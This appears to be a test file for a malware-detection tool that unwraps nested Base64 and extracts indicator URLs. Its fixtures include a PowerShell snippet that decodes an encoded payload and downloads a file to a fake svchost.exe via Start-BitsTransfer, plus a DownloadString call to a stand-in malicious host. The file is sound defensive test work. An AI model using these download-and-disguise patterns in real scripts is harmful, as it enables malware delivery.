'use strict';
// nested-b64-onion.test.js — a Base64 onion whose inner layers shrink
// under the 64-char default floor must still unwrap to the URL.
//
// examples/encoded-payloads/nested-triple-b64-url.txt is the corpus
// shape: the blob is assigned to a variable, then decoded later, so
// the FromBase64String lookback does not cover the literal. Each
// layer is ~25% shorter than the last; layer 3 is 60 chars and used
// to vanish, taking the whole chain with it (the outer cleartext is
// "just more base64", so the prune pass dropped it).

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadModules, host } = require('../helpers/load-bundle.js');

const ctx = loadModules([
  'src/constants.js',
  'src/decoder-ioc.js',
  'src/encoded-content-detector.js',
  'src/decoders/safelinks.js',
  'src/decoders/whitelist.js',
  'src/decoders/entropy.js',
  'src/decoders/ioc-extract.js',
  'src/decoders/base64-hex.js',
  'src/decoders/zlib.js',
  'src/decoders/encoding-finders.js',
  'src/decoders/encoding-decoders.js',
  'src/util/url-normalize.js',
  'src/ioc-extract.js',
]);
const { EncodedContentDetector, extractInterestingStringsCore, IOC } = ctx;

function b64(s) {
  return Buffer.from(s, 'utf8').toString('base64');
}

function hasExact(list, expected) {
  for (let i = 0; i < list.length; i++) {
    if (list[i] === expected) return true;
  }
  return false;
}

function collectUrls(findings, acc) {
  for (const f of findings || []) {
    for (const i of f.iocs || []) {
      if (i && (i.url || i.value)) acc.push(i.url || i.value);
    }
    if (f.innerFindings) collectUrls(f.innerFindings, acc);
  }
  return acc;
}

test('triple Base64 assigned to a variable unwraps to the inner URL', async () => {
  const url = 'http://malware.example.org/stage3/dropper.exe';
  const payload = b64(b64(b64(url)));
  assert.ok(payload.length > 64, 'outer blob must clear the default floor');
  assert.ok(b64(url).length < 64, 'innermost blob must be under the default floor');
  const text = [
    '$payload = "' + payload + '"',
    '$l1 = [System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($payload))',
    'Start-BitsTransfer -Source $url -Destination C:\\Windows\\Temp\\svchost.exe',
  ].join('\n');
  const det = new EncodedContentDetector();
  const findings = await det.scan(text, new TextEncoder().encode(text), { fileType: 'ps1' });
  const urls = host(collectUrls(findings, []));
  assert.equal(hasExact(urls, url), true, `expected ${url} in ${JSON.stringify(urls)}`);
});

test('short aHR0c Base64 URL is rescued without FromBase64String context', async () => {
  const url = 'http://evil.example/a';
  const blob = b64(url);
  assert.ok(blob.startsWith('aHR0c'));
  assert.ok(blob.length < 64);
  const text = 'see ' + blob + ' later';
  const det = new EncodedContentDetector();
  const findings = await det.scan(text, new TextEncoder().encode(text), { fileType: 'txt' });
  const urls = host(collectUrls(findings, []));
  assert.equal(hasExact(urls, url), true, `expected ${url} in ${JSON.stringify(urls)}`);
});

test('escaped-quote URL does not keep the trailing backslash', () => {
  const text = 'DownloadString(\\"http://malicious.example/payload\\")';
  const r = extractInterestingStringsCore(text);
  const urls = host(r.findings.filter(e => e.type === IOC.URL).map(e => e.url));
  assert.deepEqual(urls, ['http://malicious.example/payload']);
});
